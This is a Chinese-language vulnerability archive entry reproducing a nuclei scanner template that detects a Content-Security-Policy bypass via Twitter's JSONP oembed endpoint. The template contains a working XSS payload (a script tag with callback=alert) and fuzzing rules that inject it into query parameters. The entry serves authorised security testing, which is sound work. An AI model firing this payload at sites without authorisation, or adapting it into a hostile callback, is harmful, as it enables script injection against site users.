---
title: 'twitter-api-csp-bypass: Content-Security-Policy Bypass - Twitter API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: twitter-api-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/twitter-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/TIINbzL3If_VA5rRsJ62PJ5Dw-PdZ9B23YK5yMZo-VCwmDLmtbyR_cat4HX5pPPgmGIzBajP1F4wlMIpTQCQ6r1fVfAtHQVUUaAm3PQTzmWFsOyvzg
references:
- https://www.evil.blog/2017/05/twitter-xss-csp-bypass.html
- http://www.evil.blog/2017/05/twitter-xss-csp-bypass.html
- https://x.com/samczsun/status/1734790962331992172
- https://www.secjuice.com/hiding-javascript-in-png-csp-bypass/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://scotthelme.co.uk/optimising-twitters-csp-header/
- https://github.com/prinsss/twitter-web-exporter/issues/19
---

# twitter-api-csp-bypass: Content-Security-Policy Bypass - Twitter API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TIINbzL3If_VA5rRsJ62PJ5Dw-PdZ9B23YK5yMZo-VCwmDLmtbyR_cat4HX5pPPgmGIzBajP1F4wlMIpTQCQ6r1fVfAtHQVUUaAm3PQTzmWFsOyvzg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：twitter-api-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: twitter-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Twitter API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,twitter-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "twitter.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: twitter_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.twitter.com/1/statuses/oembed.json?url=https:%2F%2Ftwitter.com%2FMartina%2Fstatus%2F867710263654580226&callback=alert&_=1496363308445"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "twitter_api_csp_xss == true"
# digest: 4a0a00473045022100dfd64e6ab938750db04790aa73eacaeb7570972d575f74d418a2873b30a3e19002205c60ad14aa2bd6ff05967cbd9ea2ef5463e3866d127f3b0f49321df15c3041ea:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_twitter-api-csp-bypass-content-security-policy-bypass-twitter-api.yaml`](../../pocs/2025/2025_twitter-api-csp-bypass-content-security-policy-bypass-twitter-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/twitter-api-csp-bypass.yaml
- https://www.evil.blog/2017/05/twitter-xss-csp-bypass.html
- http://www.evil.blog/2017/05/twitter-xss-csp-bypass.html
- https://x.com/samczsun/status/1734790962331992172
- https://www.secjuice.com/hiding-javascript-in-png-csp-bypass/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://scotthelme.co.uk/optimising-twitters-csp-header/
- https://github.com/prinsss/twitter-web-exporter/issues/19
